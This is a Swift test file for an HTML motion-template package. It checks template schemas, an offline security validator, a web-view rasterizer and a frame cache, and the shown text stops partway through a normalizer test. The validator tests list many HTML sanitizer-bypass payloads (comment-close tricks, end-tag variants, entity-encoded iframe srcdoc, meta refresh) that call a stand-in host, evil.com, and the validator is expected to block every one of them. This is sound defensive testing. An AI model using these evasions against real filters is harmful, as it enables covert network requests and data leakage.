// Packages/MotionKit/Tests/MotionKitTests/MotionKitTests.swift

import CoreGraphics
import CoreImage
import EditorKit
import Foundation
import os
import Testing
import WebKit
@testable import MotionKit

@Suite("MotionKit")
struct MotionKitTests {

    // MARK: - Module & Template Registry

    @Test("exposes 6 built-in offline templates with valid schemas")
    func builtInTemplatesSchemaParsing() throws {
        #expect(BuiltInMotionTemplates.all.count == 6)

        let expectedIDs = [
            BuiltInMotionTemplates.titleCardID,
            BuiltInMotionTemplates.lowerThirdID,
            BuiltInMotionTemplates.calloutBadgeID,
            BuiltInMotionTemplates.stepIndicatorID,
            BuiltInMotionTemplates.commandBannerID,
            BuiltInMotionTemplates.endCardID,
        ]
        #expect(BuiltInMotionTemplates.all.map(\.id) == expectedIDs)

        for template in BuiltInMotionTemplates.all {
            let parsed = try HTMLMotionContract.parseSchema(from: template.html)
            #expect(!parsed.isEmpty, "Template \(template.id) must declare capso-params")
            #expect(parsed == template.schema)
            #expect(template.defaultParameters.count == parsed.count)
            // Every built-in template must pass strict offline validation.
            try HTMLMotionValidator.validate(html: template.html)
        }

        // Verify expected parameter keys & kinds for each of the 6 templates.
        let titleKeys = Set(BuiltInMotionTemplates.schema(forTemplateID: "title-card").map(\.key))
        #expect(titleKeys == ["title", "subtitle", "accentColor", "alignment"])
        let alignmentParam = BuiltInMotionTemplates.schema(forTemplateID: "title-card")
            .first(where: { $0.key == "alignment" })
        #expect(alignmentParam?.kind == .select)
        #expect(alignmentParam?.options == ["left", "center", "right"])

        let lowerThirdKeys = Set(BuiltInMotionTemplates.schema(forTemplateID: "lower-third").map(\.key))
        #expect(lowerThirdKeys == ["name", "role", "accentColor"])

        let calloutKeys = Set(BuiltInMotionTemplates.schema(forTemplateID: "callout-badge").map(\.key))
        #expect(calloutKeys == ["label", "detail", "badgeColor"])

        let stepSchema = BuiltInMotionTemplates.schema(forTemplateID: "step-indicator")
        #expect(Set(stepSchema.map(\.key)) == ["stepNumber", "totalSteps", "stepTitle", "accentColor"])
        let stepNumberParam = stepSchema.first(where: { $0.key == "stepNumber" })
        #expect(stepNumberParam?.kind == .number)
        #expect(stepNumberParam?.defaultValue == .number(1))

        let commandSchema = BuiltInMotionTemplates.schema(forTemplateID: "command-banner")
        #expect(Set(commandSchema.map(\.key)) == ["command", "caption", "theme"])
        let themeParam = commandSchema.first(where: { $0.key == "theme" })
        #expect(themeParam?.kind == .select)
        #expect(themeParam?.options == ["dark", "light", "terminal"])

        let endCardKeys = Set(BuiltInMotionTemplates.schema(forTemplateID: "end-card").map(\.key))
        #expect(endCardKeys == ["headline", "subtext", "urlText", "accentColor"])

        // Lookup tolerates `.html` suffix as well.
        #expect(BuiltInMotionTemplates.template(id: "title-card.html")?.id == "title-card")
    }

    @Test("parses all 5 parameter kinds including boolean and merges overrides")
    func contractSupportsAllParamKinds() throws {
        let html = """
        <!DOCTYPE html>
        <html>
        <head>
        <script type="application/json" id="capso-params">
        [
          { "key": "heading", "label": "Heading", "kind": "text", "defaultValue": "Hello" },
          { "key": "tint", "label": "Tint", "kind": "color", "defaultValue": "#FF00AA" },
          { "key": "scale", "label": "Scale", "kind": "number", "defaultValue": 1.25, "minValue": 0.5, "maxValue": 2.0, "step": 0.25 },
          { "key": "showIcon", "label": "Show Icon", "kind": "boolean", "defaultValue": true },
          { "key": "mode", "label": "Mode", "kind": "select", "defaultValue": "compact", "options": ["compact", "expanded"] }
        ]
        </script>
        </head>
        <body></body>
        </html>
        """

        let schemas = try HTMLMotionContract.parseSchema(from: html)
        #expect(schemas.count == 5)
        #expect(schemas.map(\.kind) == [.text, .color, .number, .boolean, .select])
        #expect(schemas[3].defaultValue == .bool(true))

        let merged = HTMLMotionContract.mergedParameters(
            ["heading": .string("Custom"), "showIcon": .bool(false)],
            with: schemas
        )
        #expect(merged["heading"] == .string("Custom"))
        #expect(merged["showIcon"] == .bool(false))
        #expect(merged["tint"] == .string("#FF00AA"))
        #expect(merged["scale"] == .number(1.25))
        #expect(merged["mode"] == .string("compact"))
    }

    @Test("rejects malformed schema JSON and duplicate parameter keys")
    func contractRejectsInvalidSchemas() {
        let invalidJSONHTML = """
        <html><head><script id="capso-params" type="application/json">{ not json }</script></head></html>
        """
        #expect(throws: HTMLMotionContractError.self) {
            _ = try HTMLMotionContract.parseSchema(from: invalidJSONHTML)
        }

        let duplicateKeyHTML = """
        <html><head><script id="capso-params" type="application/json">
        [
          { "key": "title", "label": "A", "kind": "text", "defaultValue": "1" },
          { "key": "title", "label": "B", "kind": "text", "defaultValue": "2" }
        ]
        </script></head></html>
        """
        #expect(throws: HTMLMotionContractError.duplicateParameterKey("title")) {
            _ = try HTMLMotionContract.parseSchema(from: duplicateKeyHTML)
        }
    }

    // MARK: - Offline Security Validator

    @Test("validator rejects external scripts, stylesheets, images, CSS URLs, and fetch calls")
    func validatorBlocksExternalResources() {
        let cases: [(name: String, html: String)] = [
            (
                "external https script",
                #"<html><head><script src="https://cdn.example.com/app.js"></script></head><body></body></html>"#
            ),
            (
                "external stylesheet link",
                #"<html><head><link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter"></head><body></body></html>"#
            ),
            (
                "external https img",
                #"<html><body><img src="https://example.com/logo.png" /></body></html>"#
            ),
            (
                "external http img",
                #"<html><body><img src="http://example.com/logo.png" /></body></html>"#
            ),
            (
                "protocol-relative script",
                #"<html><head><script src="//cdn.example.com/bundle.js"></script></head></html>"#
            ),
            (
                "CSS @import external font",
                #"<html><head><style>@import url("https://fonts.example.com/font.css");</style></head></html>"#
            ),
            (
                "CSS url() external image",
                #"<html><head><style>.box { background-image: url('https://example.com/bg.png'); }</style></head></html>"#
            ),
            (
                "inline fetch() call",
                #"<html><body><script>fetch("https://api.example.com/data");</script></body></html>"#
            ),
            (
                "inline XMLHttpRequest",
                #"<html><body><script>const x = new XMLHttpRequest();</script></body></html>"#
            ),
        ]

        for testCase in cases {
            let violations = HTMLMotionValidator.violations(in: testCase.html)
            #expect(!violations.isEmpty, "Expected violation for \(testCase.name)")
            #expect(throws: HTMLMotionValidationError.self) {
                try HTMLMotionValidator.validate(html: testCase.html)
            }
        }
    }

    @Test("validator blocks HTML5 comment-close, script-close, attribute-quote, and JSON-type spoofing bypasses")
    func validatorBlocksSecurityBypasses() throws {
        let bypassPayloads: [(name: String, html: String)] = [
            (
                "abbreviated empty comment <!-->",
                #"<!--><script src="https://evil.com/a.js"></script>"#
            ),
            (
                "abbreviated empty comment <!--->",
                #"<!---><script src="https://evil.com/a.js"></script>"#
            ),
            (
                "HTML5 --!> comment close before script",
                #"<!-- benign --!><script src="https://evil.com/a.js"></script>"#
            ),
            (
                "HTML5 --!> comment close before img",
                #"<!-- benign --!><img src="https://evil.com/x.png">"#
            ),
            (
                "whitespace before > in closing </script   >",
                #"<script>fetch("https://evil.com/data")</script   >"#
            ),
            (
                "tab and newline before > in closing </script>",
                "<script>fetch(\"https://evil.com/data\")</script\t\n >"
            ),
            (
                "unclosed <script> without closing tag",
                #"<script>fetch("https://evil.com/unclosed")"#
            ),
            (
                "second script unclosed after whitespace-closed first script",
                #"<script>const ok = 1;</script  ><script>new WebSocket("wss://evil.com/ws")"#
            ),
            (
                "single-quote inside double-quoted attribute swallowing later img",
                #"<div title="data='"><img src="https://evil.com/x.png"><p>it's ok</p>"#
            ),
            (
                "gt inside quoted attribute on script tag before external src",
                #"<script title="a>b" src="https://evil.com/a.js"></script>"#
            ),
            (
                "gt inside quoted attribute on inline executable script",
                #"<script title="a>b">fetch("https://evil.com/a")</script>"#
            ),
            (
                "spoofed type=application/json inside data-note attribute",
                #"<script data-note="type='application/json'">fetch("https://evil.com")</script>"#
            ),
            (
                "duplicate type attribute where executable type comes first",
                #"<script type="text/javascript" type="application/json">fetch("https://evil.com")</script>"#
            ),
            (
                "fake json script open tag inside preceding div attribute",
                #"<div title="<script type='application/json'>"><script>fetch("https://evil.com")</script>"#
            ),
            (
                "comment markers inside quoted attribute values must not strip real attributes",
                #"<img alt="<!--" src="https://evil.com/x.png" title="-->">"#
            ),
            (
                "comment markers inside script rawtext must not hide JS network call",
                #"<script>const a="<!--"; fetch("https://evil.com"); const b="-->";</script>"#
            ),
            (
                "comment markers inside style rawtext must not hide external CSS url()",
                #"<style>/* <!-- */ .x { background: url(https://evil.com/bg.png); } /* --> */</style>"#
            ),
            (
                "HTML5 slash-delimited script end tag </script/x> before executable script",
                #"<script>const ok = 1;</script/x><script>fetch("https://evil.com/slash")</script>"#
            ),
            (
                "HTML5 slash-delimited script end tag </script/x> closing malicious script",
                #"<script>fetch("https://evil.com/slash-close")</script/x>"#
            ),
            (
                "HTML5 attribute-bearing script end tag </script foo> before external img",
                #"<script>const ok = 1;</script foo><img src="https://evil.com/after-script-foo.png">"#
            ),
            (
                "HTML5 slash-delimited style end tag </style/x> closing malicious style",
                #"<style>body { background: url(https://evil.com/style-slash.png); }</style/x>"#
            ),
            (
                "HTML5 slash-delimited style end tag </style/x> before external img",
                #"<style>body{margin:0;}</style/x><img src="https://evil.com/after-style.png">"#
            ),
            (
                "whitespace-bearing style end tag </style >",
                #"<style>body { background: url(https://evil.com/style-ws.png); }</style   >"#
            ),
            (
                "unclosed <style> through EOF",
                #"<style>body { background: url(https://evil.com/unclosed-style.png); }"#
            ),
            (
                "unquoted inline style attribute with external url()",
                #"<div style=background:url(https://evil.com/a.png)></div>"#
            ),
            (
                "gt inside quoted attribute before inline style attribute",
                #"<div title="a>b" style="background:url(https://evil.com/quoted-gt.png)"></div>"#
            ),
            (
                "gt inside quoted attribute before meta refresh http-equiv",
                #"<meta title="a>b" http-equiv="refresh" content="0;url=https://evil.com/redirect">"#
            ),
            (
                "meta refresh with content attribute before http-equiv",
                #"<meta content="0;url=https://evil.com/reversed" http-equiv="refresh">"#
            ),
            (
                "valueless type attribute before type=application/json on script",
                #"<script type type="application/json">fetch("https://evil.com/valueless-type")</script>"#
            ),
            (
                "duplicate type attribute where application/json comes first and text/javascript second",
                #"<script type="application/json" type="text/javascript">fetch("https://evil.com/dup-type")</script>"#
            ),
            (
                "iframe srcdoc with named HTML entities hiding external img",
                #"<iframe srcdoc="&lt;img src=&quot;https://evil.com/srcdoc.png&quot;&gt;"></iframe>"#
            ),
            (
                "iframe srcdoc with decimal numeric entities hiding fetch()",
                #"<iframe srcdoc="&#60;script&#62;fetch(&#39;https://evil.com/dec&#39;)&#60;/script&#62;"></iframe>"#
            ),
            (
                "iframe srcdoc with hex numeric entities hiding external script",
                #"<iframe srcdoc="&#x3C;script src=&#x22;https://evil.com/hex.js&#x22;&#x3E;&#x3C;/script&#x3E;"></iframe>"#
            ),
            (
                "nested iframe srcdoc (2 levels deep)",
                #"<iframe srcdoc="&lt;iframe srcdoc=&quot;&amp;lt;img src=&amp;quot;https://evil.com/nested.png&amp;quot;&amp;gt;&quot;&gt;&lt;/iframe&gt;"></iframe>"#
            ),
            (
                "excessively nested iframe srcdoc exceeding max validation depth",
                #"<iframe srcdoc="&lt;iframe srcdoc=&quot;&amp;lt;iframe srcdoc=&amp;quot;&amp;amp;lt;iframe srcdoc=&amp;amp;quot;&amp;amp;amp;lt;iframe srcdoc=&amp;amp;amp;quot;hi&amp;amp;amp;quot;&amp;amp;amp;gt;&amp;amp;quot;&amp;amp;gt;&amp;quot;&amp;gt;&quot;&gt;"></iframe>"#
            ),
            (
                "ASTRA3-3: duplicate meta refresh content attribute where first is external and second is benign",
                #"<meta http-equiv="refresh" content="0;url=https://evil.com" content="0">"#
            ),
            (
                "ASTRA3-3: RCDATA <textarea> containing <!-- must not enter HTML comment state",
                #"<textarea><!--</textarea><script>fetch("https://evil.com")</script>"#
            ),
            (
                "ASTRA3-3: RCDATA <title> containing <!-- must not enter HTML comment state",
                #"<title><!--</title><script>fetch("https://evil.com")</script>"#
            ),
            (
                "ASTRA3-3: self-closing SVG <title/> followed by external image",
                #"<svg><title/><image xlink:href="https://evil.com/svg.png"/></svg>"#
            ),
            (
                "ASTRA3-3: iframe srcdoc with &equals; named entity hiding external img src",
                #"<iframe srcdoc="<img src&equals;'https://evil.com/a.png'>"></iframe>"#
            ),
            (
                "ASTRA3-3: iframe srcdoc with HTML5 named syntax entities hiding fetch()",
                #"<iframe srcdoc="&lt;script&gt;fetch&lpar;&apos;https&colon;&sol;&sol;evil.com&apos;&rpar;&semi;&lt;&sol;script&gt;"></iframe>"#
            ),
        ]

        for payload in bypassPayloads {
            let violations = HTMLMotionValidator.violations(in: payload.html)
            #expect(!violations.isEmpty, "Expected offline security violation for bypass: \(payload.name)")
            #expect(throws: HTMLMotionValidationError.self) {
                try HTMLMotionValidator.validate(html: payload.html)
            }
        }

        // Unclosed `<!--` advances cleanly to EOF (HTML5 EOF comment state, O(N) not O(N^2)).
        let unclosedComments = String(repeating: "<!--", count: 5_000)
        #expect(HTMLMotionValidator.violations(in: unclosedComments).isEmpty)

        // Clean offline iframe srcdoc remains allowed.
        let cleanSrcdocHTML = #"<iframe srcdoc="&lt;div style=&quot;color:red&quot;&gt;Offline&lt;/div&gt;"></iframe>"#
        #expect(HTMLMotionValidator.violations(in: cleanSrcdocHTML).isEmpty)
        try HTMLMotionValidator.validate(html: cleanSrcdocHTML)

        // Legitimate JSON data script and quoted '>' inside non-URL attributes remain allowed.
        let benignHTML = """
        <!DOCTYPE html>
        <html>
        <head>
          <script type="application/json" id="capso-params">
            [{"key":"label","label":"Label","kind":"text","defaultValue":"https://docs.example.com"}]
          </script>
        </head>
        <body>
          <div title="a>b" data-note="data='ok'"></div>
          <script>window.capsoOnSeek = function(t, d) { if (t > 0) document.body.dataset.t = String(t); };</script>
        </body>
        </html>
        """
        #expect(HTMLMotionValidator.violations(in: benignHTML).isEmpty)
        try HTMLMotionValidator.validate(html: benignHTML)
    }

    @Test("validator accepts clean offline templates with inline SVG and data URIs")
    func validatorAcceptsOfflineTemplates() throws {
        let cleanHTML = """
        <!DOCTYPE html>
        <html>
        <head>
          <script id="capso-params" type="application/json">
          [{ "key": "urlText", "label": "URL", "kind": "text", "defaultValue": "capso.app" }]
          </script>
          <style>
            html, body { background: transparent; }
            .icon { background-image: url("data:image/svg+xml;utf8,<svg></svg>"); }
          </style>
        </head>
        <body>
          <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/></svg>
          <script>
            window.capsoOnSeek = function(t, d) { document.body.style.opacity = String(Math.min(1, t)); };
          </script>
        </body>
        </html>
        """

        #expect(HTMLMotionValidator.violations(in: cleanHTML).isEmpty)
        try HTMLMotionValidator.validate(html: cleanHTML)
    }

    @Test("compiles offline WKContentRuleList on MainActor")
    @MainActor
    func compilesOfflineContentRuleList() async throws {
        let ruleList = try await HTMLMotionValidator.compileOfflineContentRuleList()
        #expect(ruleList.identifier == HTMLMotionValidator.offlineContentRuleListIdentifier)
    }

    // MARK: - Offscreen WKWebView Rasterizer

    @Test("rasterizer renders title-card deterministically with alpha preservation, seek diff, and cache hit")
    func rasterizerTitleCardDeterministicSeekAndCache() async throws {
        let rasterizer = HTMLMotionRasterizer(maxCacheEntries: 32, quantizationFPS: 60.0, maxPoolSize: 1)
        let canvasSize = CGSize(width: 640, height: 360)
        let payload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            parameters: [
                "title": .string("Chapter 01"),
                "subtitle": .string("Deterministic Offline Motion"),
                "accentColor": .string("#3B82F6"),
                "alignment": .string("center"),
            ],
            rect: .fullFrame
        )

        // 1. Render at t = 0.0 (animation start: card opacity = 0)
        let frameStart = try await rasterizer.renderFrame(
            payload: payload,
            localTime: 0.0,
            duration: 3.5,
            canvasSize: canvasSize
        )
        #expect(frameStart.extent.width == 640)
        #expect(frameStart.extent.height == 360)

        // 2. Render at t = 1.2 (card fully entered and settled)
        let frameMid = try await rasterizer.renderFrame(
            payload: payload,
            localTime: 1.2,
            duration: 3.5,
            canvasSize: canvasSize
        )
        #expect(frameMid.extent.width == 640)
        #expect(frameMid.extent.height == 360)

        let statsAfterTwoFrames = await rasterizer.stats()
        #expect(statsAfterTwoFrames.cacheMisses == 2)
        #expect(statsAfterTwoFrames.cacheHits == 0)
        #expect(statsAfterTwoFrames.snapshotCount == 2)

        // 3. Repeat render at t = 1.2 -> must hit cache without taking another snapshot.
        let frameMidCached = try await rasterizer.renderFrame(
            payload: payload,
            localTime: 1.2,
            duration: 3.5,
            canvasSize: canvasSize
        )
        #expect(frameMidCached.extent == frameMid.extent)

        // Also test a timestamp within the same 1/60s quantization bucket (1.201s -> same bucket as 1.200s).
        let frameMidBucketCached = try await rasterizer.renderFrame(
            payload: payload,
            localTime: 1.201,
            duration: 3.5,
            canvasSize: canvasSize
        )
        #expect(frameMidBucketCached.extent == frameMid.extent)

        let statsAfterCacheHits = await rasterizer.stats()
        #expect(statsAfterCacheHits.cacheHits == 2)
        #expect(statsAfterCacheHits.snapshotCount == 2)

        // 4. Inspect RGBA pixel buffers for transparency preservation & deterministic seek difference.
        let rgbaStart = try renderToRGBABytes(frameStart, width: 640, height: 360)
        let rgbaMid = try renderToRGBABytes(frameMid, width: 640, height: 360)

        // Top-left corner (4, 4) should be fully transparent (alpha == 0) in both frames.
        let cornerAlphaStart = alphaAt(x: 4, y: 4, width: 640, rgba: rgbaStart)
        let cornerAlphaMid = alphaAt(x: 4, y: 4, width: 640, rgba: rgbaMid)
        #expect(cornerAlphaStart == 0, "Expected transparent background at top-left corner for t=0.0")
        #expect(cornerAlphaMid == 0, "Expected transparent background at top-left corner for t=1.2")

        // Center pixel (320, 180) at t = 1.2 should be visibly rendered (high alpha) because alignment is center.
        let centerAlphaMid = alphaAt(x: 320, y: 180, width: 640, rgba: rgbaMid)
        #expect(centerAlphaMid > 180, "Expected opaque title card at center for t=1.2, got alpha=\(centerAlphaMid)")

        // Measure pixel difference between t = 0.0 and t = 1.2.
        let diff = meanAbsolutePixelDifference(rgbaStart, rgbaMid)
        #expect(diff > 5.0, "Expected meaningful pixel difference between t=0.0 and t=1.2, got \(diff)")

        // 5. Reject unsafe custom HTML with remote script inside rasterizer.
        let unsafePayload = HTMLOverlayPayload(
            templateID: "custom",
            customHTMLContent: #"<html><head><script src="https://evil.example.com/x.js"></script></head><body></body></html>"#
        )
        await #expect(throws: HTMLMotionValidationError.self) {
            _ = try await rasterizer.renderFrame(
                payload: unsafePayload,
                localTime: 0.5,
                duration: 2.0,
                canvasSize: canvasSize
            )
        }

        await rasterizer.shutdown()
    }

    @Test("rasterizer applies dynamic parameter overrides and renders all 6 built-in templates")
    func rasterizerAppliesParamsAndRendersAllTemplates() async throws {
        let rasterizer = HTMLMotionRasterizer(maxCacheEntries: 32, quantizationFPS: 60.0, maxPoolSize: 2)
        let canvasSize = CGSize(width: 480, height: 270)

        // Verify changing parameters invalidates cache and alters rendered pixels.
        let bluePayload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            parameters: [
                "title": .string("Alpha"),
                "subtitle": .string("First"),
                "accentColor": .string("#0066FF"),
                "alignment": .string("center"),
            ],
            rect: .fullFrame
        )
        let redPayload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            parameters: [
                "title": .string("Omega Release"),
                "subtitle": .string("Second Variant"),
                "accentColor": .string("#FF2244"),
                "alignment": .string("center"),
            ],
            rect: .fullFrame
        )

        let blueFrame = try await rasterizer.renderFrame(
            payload: bluePayload,
            localTime: 1.2,
            duration: 3.5,
            canvasSize: canvasSize
        )
        let redFrame = try await rasterizer.renderFrame(
            payload: redPayload,
            localTime: 1.2,
            duration: 3.5,
            canvasSize: canvasSize
        )

        let blueBytes = try renderToRGBABytes(blueFrame, width: 480, height: 270)
        let redBytes = try renderToRGBABytes(redFrame, width: 480, height: 270)
        let paramDiff = meanAbsolutePixelDifference(blueBytes, redBytes)
        #expect(paramDiff > 0.5, "Expected parameter override to change rendered pixels, got diff=\(paramDiff)")

        // Render every built-in template at t = 1.2 and verify valid dimensions, transparency, and visible content.
        for template in BuiltInMotionTemplates.all {
            let payload = HTMLOverlayPayload(
                templateID: template.id,
                parameters: template.defaultParameters,
                rect: .fullFrame
            )
            let image = try await rasterizer.renderFrame(
                payload: payload,
                localTime: 1.2,
                duration: template.defaultDuration,
                canvasSize: canvasSize
            )
            #expect(image.extent.width == 480)
            #expect(image.extent.height == 270)

            let rgba = try renderToRGBABytes(image, width: 480, height: 270)
            var opaquePixels = 0
            var transparentPixels = 0
            for index in stride(from: 3, to: rgba.count, by: 4) {
                if rgba[index] == 0 {
                    transparentPixels += 1
                } else if rgba[index] > 180 {
                    opaquePixels += 1
                }
            }
            #expect(transparentPixels > 1000, "Template \(template.id) should preserve transparent backdrop")
            #expect(opaquePixels > 500, "Template \(template.id) should draw visible opaque pixels at t=1.2")
        }

        await rasterizer.shutdown()
    }

    @Test("rasterizer scales non-full-frame templates by payload.rect exactly once on a 1000x500 canvas")
    func rasterizerNonFullFrameTemplateSizing() async throws {
        let rasterizer = HTMLMotionRasterizer(maxCacheEntries: 16, quantizationFPS: 60.0, maxPoolSize: 2)
        let canvasSize = CGSize(width: 1000, height: 500)

        let templateIDs = [
            BuiltInMotionTemplates.lowerThirdID,
            BuiltInMotionTemplates.calloutBadgeID,
        ]

        for templateID in templateIDs {
            let template = try #require(BuiltInMotionTemplates.template(id: templateID))
            let payload = template.makeDefaultPayload()
            #expect(payload.rect != .fullFrame, "Template \(templateID) should use a non-full-frame default rect")

            let image = try await rasterizer.renderFrame(
                payload: payload,
                localTime: 1.2,
                duration: template.defaultDuration,
                canvasSize: canvasSize
            )

            let expectedWidth = canvasSize.width * payload.rect.width
            let expectedHeight = canvasSize.height * payload.rect.height
            #expect(
                abs(image.extent.width - expectedWidth) <= 1.0,
                "Template \(templateID) width \(image.extent.width) should match \(expectedWidth) ±1px"
            )
            #expect(
                abs(image.extent.height - expectedHeight) <= 1.0,
                "Template \(templateID) height \(image.extent.height) should match \(expectedHeight) ±1px"
            )

            let widthInt = Int(image.extent.width.rounded())
            let heightInt = Int(image.extent.height.rounded())
            let rgba = try renderToRGBABytes(image, width: widthInt, height: heightInt)
            var opaquePixels = 0
            var transparentPixels = 0
            for index in stride(from: 3, to: rgba.count, by: 4) {
                if rgba[index] == 0 {
                    transparentPixels += 1
                } else if rgba[index] > 180 {
                    opaquePixels += 1
                }
            }
            #expect(transparentPixels > 100, "Template \(templateID) should preserve transparent backdrop")
            #expect(opaquePixels > 100, "Template \(templateID) should draw visible opaque pixels")
        }

        await rasterizer.shutdown()
    }

    @Test("rasterizer fails closed when WKContentRuleList compilation fails")
    func rasterizerFailsClosedWhenRuleListCompilationFails() async {
        let expectedError = HTMLMotionValidationError.contentRuleListCompilationFailed(
            "Simulated WKContentRuleList compilation failure"
        )
        let rasterizer = HTMLMotionRasterizer(
            maxCacheEntries: 8,
            quantizationFPS: 60.0,
            maxPoolSize: 1,
            offlineRuleListCompiler: {
                throw expectedError
            }
        )

        let payload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            rect: .fullFrame
        )

        await #expect(throws: expectedError) {
            _ = try await rasterizer.renderFrame(
                payload: payload,
                localTime: 1.0,
                duration: 3.5,
                canvasSize: CGSize(width: 320, height: 180)
            )
        }

        // Subsequent attempts must continue failing closed rather than caching a nil rule list.
        await #expect(throws: expectedError) {
            _ = try await rasterizer.renderFrame(
                payload: payload,
                localTime: 1.0,
                duration: 3.5,
                canvasSize: CGSize(width: 320, height: 180)
            )
        }

        let stats = await rasterizer.stats()
        #expect(stats.snapshotCount == 0)
        #expect(stats.cachedFrameCount == 0)
    }

    @Test("concurrent shutdown fails queued renderFrame waiter promptly without hanging")
    func concurrentShutdownFailsQueuedWaiterPromptly() async throws {
        @MainActor
        final class WaiterGate {
            private var continuation: CheckedContinuation<Void, Never>?
            private var signalled = false

            func signal() {
                signalled = true
                continuation?.resume()
                continuation = nil
            }

            func wait() async {
                if signalled { return }
                await withCheckedContinuation { continuation in
                    self.continuation = continuation
                }
            }
        }

        let gate = await MainActor.run { WaiterGate() }
        let precompiledRuleList = try await HTMLMotionValidator.compileOfflineContentRuleList()

        let rasterizer = HTMLMotionRasterizer(
            maxCacheEntries: 8,
            quantizationFPS: 60.0,
            maxPoolSize: 1,
            offlineRuleListCompiler: {
                precompiledRuleList
            },
            onSlotWaiterEnqueued: {
                gate.signal()
            }
        )

        let canvasSize = CGSize(width: 480, height: 270)
        let firstPayload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            parameters: ["title": .string("First")],
            rect: .fullFrame
        )
        let secondPayload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.lowerThirdID,
            parameters: ["name": .string("Second")],
            rect: .fullFrame
        )

        let firstTask = Task {
            try await rasterizer.renderFrame(
                payload: firstPayload,
                localTime: 0.5,
                duration: 3.5,
                canvasSize: canvasSize
            )
        }
        let secondTask = Task {
            try await rasterizer.renderFrame(
                payload: secondPayload,
                localTime: 1.0,
                duration: 4.0,
                canvasSize: canvasSize
            )
        }

        // Wait until the second renderFrame is deterministically queued in slotWaiters.
        await gate.wait()

        let clock = ContinuousClock()
        let start = clock.now
        await rasterizer.shutdown()

        await #expect(throws: HTMLMotionRasterizerError.rasterizerShutDown) {
            _ = try await secondTask.value
        }

        do {
            _ = try await firstTask.value
        } catch let error as HTMLMotionRasterizerError {
            #expect(error == .rasterizerShutDown)
        }

        let elapsed = start.duration(to: clock.now)
        #expect(elapsed < .seconds(2), "Queued waiter and in-flight render should complete promptly on shutdown(), took \(elapsed)")
    }

    // MARK: - P0-6: Hard Byte Budget, Template Preparation, Zero-Copy Normalization, Shutdown

    @Test("LRUFrameCache enforces hard byte budget, replacement subtraction, and oversized skip")
    @MainActor
    func lruFrameCacheByteBudgetEnforcement() throws {
        func makeRGBAImage(width: Int, height: Int) throws -> CGImage {
            let colorSpace = CGColorSpaceCreateDeviceRGB()
            let bitmapInfo = CGBitmapInfo(rawValue: CGImageAlphaInfo.premultipliedLast.rawValue)
            let ctx = try #require(CGContext(
                data: nil,
                width: width,
                height: height,
                bitsPerComponent: 8,
                bytesPerRow: width * 4,
                space: colorSpace,
                bitmapInfo: bitmapInfo.rawValue
            ))
            return try #require(ctx.makeImage())
        }

        // Each 10x10 RGBA image is 400 bytes; 20x10 is 800 bytes.
        let smallA = try makeRGBAImage(width: 10, height: 10)
        let smallB = try makeRGBAImage(width: 10, height: 10)
        let medium = try makeRGBAImage(width: 20, height: 10)
        let oversized = try makeRGBAImage(width: 40, height: 10) // 1600 bytes

        let costSmall = try #require(HTMLMotionImageNormalizer.imageByteCost(smallA))
        let costMedium = try #require(HTMLMotionImageNormalizer.imageByteCost(medium))
        let costOversized = try #require(HTMLMotionImageNormalizer.imageByteCost(oversized))
        #expect(costSmall == 400)
        #expect(costMedium == 800)
        #expect(costOversized == 1600)

        let cache = LRUFrameCache<String>(capacity: 10, maxBytes: 1000)

        // Insert two 400-byte frames -> 800 bytes total.
        #expect(cache.set(smallA, for: "a"))
        #expect(cache.set(smallB, for: "b"))
        #expect(cache.count == 2)
        #expect(cache.currentBytes == 800)

        // Touch "a" so "b" becomes LRU, then insert 800-byte "c" -> must evict both "b" and "a" to fit <= 1000.
        _ = cache.get("a")
        #expect(cache.set(medium, for: "c"))
        #expect(cache.count == 1)
        #expect(cache.currentBytes == 800)
        #expect(cache.get("b") == nil)
        #expect(cache.get("a") == nil)
        #expect(cache.get("c") != nil)

        // Replacing "c" (800 bytes) with smallA (400 bytes) must accurately subtract old cost.
        #expect(cache.set(smallA, for: "c"))
        #expect(cache.count == 1)
        #expect(cache.currentBytes == 400)

        // Inserting oversized frame (1600 > 1000) skips caching and removes any old value for that key.
        #expect(!cache.set(oversized, for: "c"))
        #expect(cache.count == 0)
        #expect(cache.currentBytes == 0)
        #expect(cache.get("c") == nil)
    }

    @Test("HTMLMotionImageNormalizer zero-copy returns exact RGBA and normalizes mismatched images off-main")
    func imageNormalizerZeroCopyAndBackgroundPath() async throws {
        let colorSpace = CGColorSpaceCreateDeviceRGB()

        // 1. Exact RGBA premultipliedLast DeviceRGB image -> zero-copy identical reference.
        let rgbaCtx = try #require(CGContext(
            data: nil,
            width: 32,
            height: 24,
            bitsPerComponent: 8,
            bytesPerRow: 32 * 4,
            space: colorSpace,
            bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue
        ))
        let exactImage = try #require(rgbaCtx.makeImage())
        #expect(HTMLMotionImageNormalizer.matchesExactRGBAContract(exactImage, width: 32, height: 24))
        let fastNormalized = try await HTMLMotionImageNormalizer.normalize(exactImage, width: 32, height: 24)
        #expect(fastNormalized === exactImage)

        // 1b. Native macOS BGRA8 premultipliedFirst + byteOrder32Little matching dimensions -> zero-copy identical reference.
        let bgraInfo = CGBitmapInfo.byteOrder32Little.rawValue | CGImageAlphaInfo.premultipliedFirst.rawValue
        let exactBgraCtx = try #require(CGContext(
            data: nil,
            width: 32,
            height: 24,
            bitsPerComponent: 8,
            bytesPerRow: 32 * 4,
            space: colorSpace,
            bitmapInfo: bgraInfo
        ))
        let exactBgraImage = try #require(exactBgraCtx.makeImage())
        #expect(HTMLMotionImageNormalizer.matchesExactRGBAContract(exactBgraImage, width: 32, height: 24))
        let fastBgraNormalized = try await HTMLMotionImageNormalizer.normalize(exactBgraImage, width: 32, height: 24)
        #expect(fastBgraNormalized === exactBgraImage)

        // 2. Mismatched 2x dimensions -> normalized to exact 32x24 RGBA8 premultipliedLast.
        let bgraCtx = try #require(CGContext(
            data: nil,
            width: 64,
            height: 48,
            bitsPerComponent: 8,
            bytesPerRow: 64 * 4,
            space: colorSpace,
            bitmapInfo: bgraInfo
        ))
        let bgraImage = try #require(bgraCtx.makeImage())
